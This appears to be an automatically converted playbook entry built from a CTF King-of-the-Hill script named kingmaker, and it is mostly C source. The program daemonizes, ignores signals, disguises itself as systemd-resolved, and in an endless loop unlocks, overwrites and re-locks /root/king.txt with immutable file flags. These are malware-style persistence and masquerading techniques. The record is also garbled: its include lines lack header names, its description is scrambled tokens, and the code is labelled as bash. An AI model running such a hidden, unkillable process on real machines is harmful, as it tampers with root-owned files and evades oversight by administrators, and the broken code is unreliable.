---
id: script-kingmaker-88fac4
name: kingmaker
description: include include include include include include include include define KING_PATH "/root/king.txt" define KING_USERNAME "Aquinas"
category: misc
triggers: [kingmaker, miscellaneous]
tools: [file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-e5a348ef23fb
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# kingmaker

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `chrispritchard-ctf-writeups-e5a348ef23fb.json` (`TECH-1C086DCAA0307BE8`)
**Source validation:** `imported`

## When to use

- kingmaker
- miscellaneous

## Steps

### 1. Review the documented script

include include include include include include include include define KING_PATH "/root/king.txt" define KING_USERNAME "Aquinas"

**Expected:** The script's inputs and assumptions match the target.

### 2. kingmaker

Run the documented kingmaker script with challenge-specific values.

```bash
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define KING_PATH "/root/king.txt"
#define KING_USERNAME "Aquinas"

static inline void set_title(int argc, char **argv, const char *title) {
    int space = 0;

    for (int i = 0; i < argc; i++)
        space += strlen(argv[i]) + 1;

    memset(argv[0], '\0', space);
    strncpy(argv[0], title, space - 1);
}

static inline void write_file() {
    FILE *fp;

    fp = fopen(KING_PATH, "r");

    // unlock
    int flag = 0;
    ioctl(fileno(fp), FS_IOC_SETFLAGS, &flag);
    fclose(fp);

    chmod(KING_PATH, S_IWUSR | S_IRUSR);

    fp = fopen(KING_PATH, "w");
    fputs(KING_USERNAME, fp);
    fclose(fp);

    fp = fopen(KING_PATH, "r");

    chmod(KING_PATH, S_IRUSR | S_IRGRP | S_IROTH);

    // lock
    flag = 16;
    ioctl(fileno(fp), FS_IOC_SETFLAGS, &flag);

    fclose(fp);
}

int main(int argc, char *argv[]) {
    if (fork() != 0) exit(0);
    setsid();

    for (int i = 0; i < 10; i++)
      signal(i, SIG_IGN);

    set_title(argc, argv, "/lib/systemd/systemd-resolved");

    for (;;) {
        write_file();
        usleep(1000);
    }
}
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`KING_PATH`, `KING_USERNAME`, `FILE`, `FS_IOC_SETFLAGS`, `S_IWUSR`, `S_IRUSR`, `S_IRGRP`, `S_IROTH`, `SIG_IGN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
